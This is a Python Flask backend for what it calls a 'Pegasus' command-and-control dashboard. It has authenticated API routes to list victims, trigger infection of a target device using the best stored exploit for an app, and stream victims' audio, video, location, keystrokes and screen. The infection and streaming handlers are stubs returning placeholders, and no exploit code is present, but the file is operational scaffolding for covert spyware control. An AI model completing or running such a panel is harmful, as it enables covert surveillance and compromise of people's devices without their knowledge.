#!/usr/bin/env python3
"""
God-Tier Pegasus Dashboard Backend
Deployment page backend for the C2 server
"""

from flask import Flask, render_template, request, jsonify, Response
from flask_cors import CORS
import sqlite3
import json
import logging
from datetime import datetime
import os
import sys

# Add parent directory to path for imports
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from server.db import DatabaseManager
from server.exploit_db import ExploitDatabase
from server.secure_config import secure_config
from server.auth import auth_manager, require_auth, require_permission, require_role, rate_limit

# Initialize Flask app with secure configuration
app = Flask(__name__, template_folder='../web')
config = secure_config.get_config()

# Set secure configuration
app.secret_key = config['security']['secret_key']
app.config['DEBUG'] = config['server']['debug']

# Configure CORS
CORS(app, 
     origins=config['security']['cors']['allowed_origins'],
     methods=config['security']['cors']['allowed_methods'],
     allow_headers=config['security']['cors']['allowed_headers'])

# Initialize database managers
db_manager = DatabaseManager(config['database']['path'])
exploit_db = ExploitDatabase()

# Setup secure logging
logging.basicConfig(
    level=getattr(logging, config['logging']['level']),
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(config['logging']['file']),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger('PegasusDashboard')

@app.route('/')
def dashboard():
    """Main dashboard page"""
    try:
        # Get statistics
        stats = db_manager.get_statistics()
        active_victims = db_manager.get_active_victims()
        exploit_stats = exploit_db.get_exploit_statistics()
        
        return render_template('index.html', 
                             stats=stats,
                             victims=active_victims,
                             exploit_stats=exploit_stats)
        
    except Exception as e:
        logger.error(f"Error loading dashboard: {e}")
        return f"Error loading dashboard: {e}", 500

@app.route('/api/auth/login', methods=['POST'])
@rate_limit
def login():
    """Authentication endpoint"""
    try:
        data = request.get_json()
        if not data:
            return jsonify({'error': 'Invalid JSON data'}), 400
        
        username = data.get('username')
        password = data.get('password')
        
        if not username or not password:
            return jsonify({'error': 'Username and password required'}), 400
        
        # Authenticate user
        user_info = auth_manager.authenticate_user(username, password)
        if not user_info:
            return jsonify({'error': 'Invalid credentials'}), 401
        
        # Generate token
        token = auth_manager.generate_token(user_info)
        
        return jsonify({
            'token': token,
            'user': {
                'username': user_info['username'],
                'roles': user_info['roles']
            }
        })
        
    except Exception as e:
        logger.error(f"Login error: {e}")
        return jsonify({'error': 'Internal server error'}), 500

@app.route('/api/auth/logout', methods=['POST'])
@require_auth
def logout():
    """Logout endpoint"""
    # In a more sophisticated system, you would blacklist the token
    return jsonify({'message': 'Logged out successfully'})

@app.route('/api/auth/verify', methods=['GET'])
@require_auth
def verify_token():
    """Verify token endpoint"""
    return jsonify({
        'valid': True,
        'user': {
            'username': request.user['username'],
            'roles': request.user['roles']
        }
    })

@app.route('/api/victims')
@require_auth
@require_permission('read')
@rate_limit
def api_victims():
    """API endpoint for victims data"""
    try:
        victims = db_manager.get_active_victims()
        return jsonify(victims)
        
    except Exception as e:
        logger.error(f"Error getting victims: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/streams/<device_id>')
@require_auth
@require_permission('read')
@rate_limit
def api_streams(device_id):
    """API endpoint for victim streams"""
    try:
        # Validate device_id input
        if not device_id or len(device_id) > 100:
            return jsonify({"error": "Invalid device_id"}), 400
            
        streams = db_manager.get_victim_streams(device_id)
        return jsonify(streams)
        
    except Exception as e:
        logger.error(f"Error getting streams: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/exploits')
@require_auth
@require_permission('read')
@rate_limit
def api_exploits():
    """API endpoint for exploits data"""
    try:
        exploits = []
        for exploit_id, exploit in exploit_db.exploits.items():
            exploits.append({
                'id': exploit_id,
                **exploit
            })
        
        return jsonify(exploits)
        
    except Exception as e:
        logger.error(f"Error getting exploits: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/infect', methods=['POST'])
@require_auth
@require_permission('write')
@require_role('operator')
@rate_limit
def api_infect():
    """API endpoint to trigger infection"""
    try:
        data = request.get_json()
        if not data:
            return jsonify({"error": "Invalid JSON data"}), 400
            
        target_id = data.get('target_id')
        app_name = data.get('app')
        
        # Validate input
        if not target_id or not app_name:
            return jsonify({"error": "Missing target_id or app"}), 400
            
        if len(target_id) > 100 or len(app_name) > 50:
            return jsonify({"error": "Invalid input length"}), 400
        
        # Get best exploit for the target app
        best_exploit = exploit_db.get_best_exploit(app_name)
        
        if best_exploit:
            logger.info(f"🎯 User {request.user['username']} triggering infection for {target_id} using {app_name}")
            
            # Here you would trigger the actual infection
            # For now, we'll just log it
            return jsonify({
                "status": "success",
                "message": f"Infection triggered for {target_id}",
                "exploit_used": best_exploit['name']
            })
        else:
            return jsonify({"error": f"No exploit available for {app_name}"}), 404
            
    except Exception as e:
        logger.error(f"Error triggering infection: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/stream/<device_id>/<stream_type>')
@require_auth
@require_permission('read')
@rate_limit
def api_stream(device_id, stream_type):
    """API endpoint for live streaming"""
    try:
        # Validate inputs
        if not device_id or len(device_id) > 100:
            return jsonify({"error": "Invalid device_id"}), 400
            
        if not stream_type or len(stream_type) > 50:
            return jsonify({"error": "Invalid stream_type"}), 400
            
        # Validate stream type
        valid_stream_types = ['audio', 'video', 'location', 'keylog', 'screen']
        if stream_type not in valid_stream_types:
            return jsonify({"error": f"Invalid stream type. Must be one of {valid_stream_types}"}), 400
        
        # This would handle live streaming of victim data
        # For now, return a placeholder response
        return jsonify({
            "device_id": device_id,
            "stream_type": stream_type,
            "status": "streaming",
            "data": "Live stream data would be here"
        })
        
    except Exception as e:
        logger.error(f"Error handling stream: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/statistics')
@require_auth
@require_permission('read')
@rate_limit
def api_statistics():
    """API endpoint for server statistics"""
    try:
        stats = db_manager.get_statistics()
        exploit_stats = exploit_db.get_exploit_statistics()
        
        return jsonify({
            "database_stats": stats,
            "exploit_stats": exploit_stats,
            "server_uptime": "Running",
            "timestamp": datetime.now().isoformat()
        })
        
    except Exception as e:
        logger.error(f"Error getting statistics: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/exploits/<app_name>')
@require_auth
@require_permission('read')
@rate_limit
def api_exploits_by_app(app_name):
    """API endpoint for exploits by app"""
    try:
        # Validate app_name input
        if not app_name or len(app_name) > 50:
            return jsonify({"error": "Invalid app_name"}), 400
            
        exploits = exploit_db.get_exploits_by_app(app_name)
        return jsonify(exploits)
        
    except Exception as e:
        logger.error(f"Error getting exploits by app: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/victim/<device_id>/status', methods=['POST'])
@require_auth
@require_permission('write')
@rate_limit
def api_update_victim_status(device_id):
    """API endpoint to update victim status"""
    try:
        # Validate device_id
        if not device_id or len(device_id) > 100:
            return jsonify({"error": "Invalid device_id"}), 400
            
        data = request.get_json()
        if not data:
            return jsonify({"error": "Invalid JSON data"}), 400
            
        status = data.get('status')
        
        if not status:
            return jsonify({"error": "Missing status"}), 400
        
        success = db_manager.update_victim_status(device_id, status)
        
        if success:
            logger.info(f"User {request.user['username']} updated device {device_id} status to {status}")
            return jsonify({"status": "success", "message": f"Updated {device_id} to {status}"})
        else:
            return jsonify({"error": "Failed to update status"}), 500
            
    except Exception as e:
        logger.error(f"Error updating victim status: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/cleanup', methods=['POST'])
@require_auth
@require_permission('admin')
@rate_limit
def api_cleanup():
    """API endpoint for database cleanup"""
    try:
        data = request.get_json()
        if not data:
            return jsonify({"error": "Invalid JSON data"}), 400
            
        days = data.get('days', 30)
        
        # Validate days parameter
        if not isinstance(days, int) or days < 0 or days > 365:
            return jsonify({"error": "Invalid days parameter. Must be between 0 and 365"}), 400
        
        # Cleanup old data
        cleaned_streams = db_manager.cleanup_old_data(days)
        cleaned_exploits = exploit_db.cleanup_old_exploits(days)
        
        logger.info(f"User {request.user['username']} performed cleanup for {days} days")
        
        return jsonify({
            "status": "success",
            "message": f"Cleaned up data older than {days} days",
            "cleaned_streams": cleaned_streams,
            "cleaned_exploits": cleaned_exploits
        })
        
    except Exception as e:
        logger.error(f"Error during cleanup: {e}")
        return jsonify({"error": str(e)}), 500

@app.route('/api/backup', methods=['POST'])
@require_auth
@require_permission('admin')
@rate_limit
def api_backup():
    """API endpoint for database backup"""
    try:
        backup_path = f"backup_{datetime.now().strftime('%Y%m%d_%H%M%S')}.db"
        success = db_manager.backup_database(backup_path)
        
        if success:
            logger.info(f"User {request.user['username']} created database backup: {backup_path}")
            return jsonify({
                "status": "success",
                "message": f"Database backed up to {backup_path}",
                "backup_path": backup_path
            })
        else:
            return jsonify({"error": "Backup failed"}), 500
            
    except Exception as e:
        logger.error(f"Error during backup: {e}")
        return jsonify({"error": str(e)}), 500

@app.errorhandler(404)
def not_found(error):
    """Handle 404 errors"""
    return jsonify({"error": "Endpoint not found"}), 404

@app.errorhandler(500)
def internal_error(error):
    """Handle 500 errors"""
    return jsonify({"error": "Internal server error"}), 500

if __name__ == '__main__':
    logger.info("🚀 Starting Pegasus Dashboard...")
    app.run(host='0.0.0.0', port=8080, debug=True)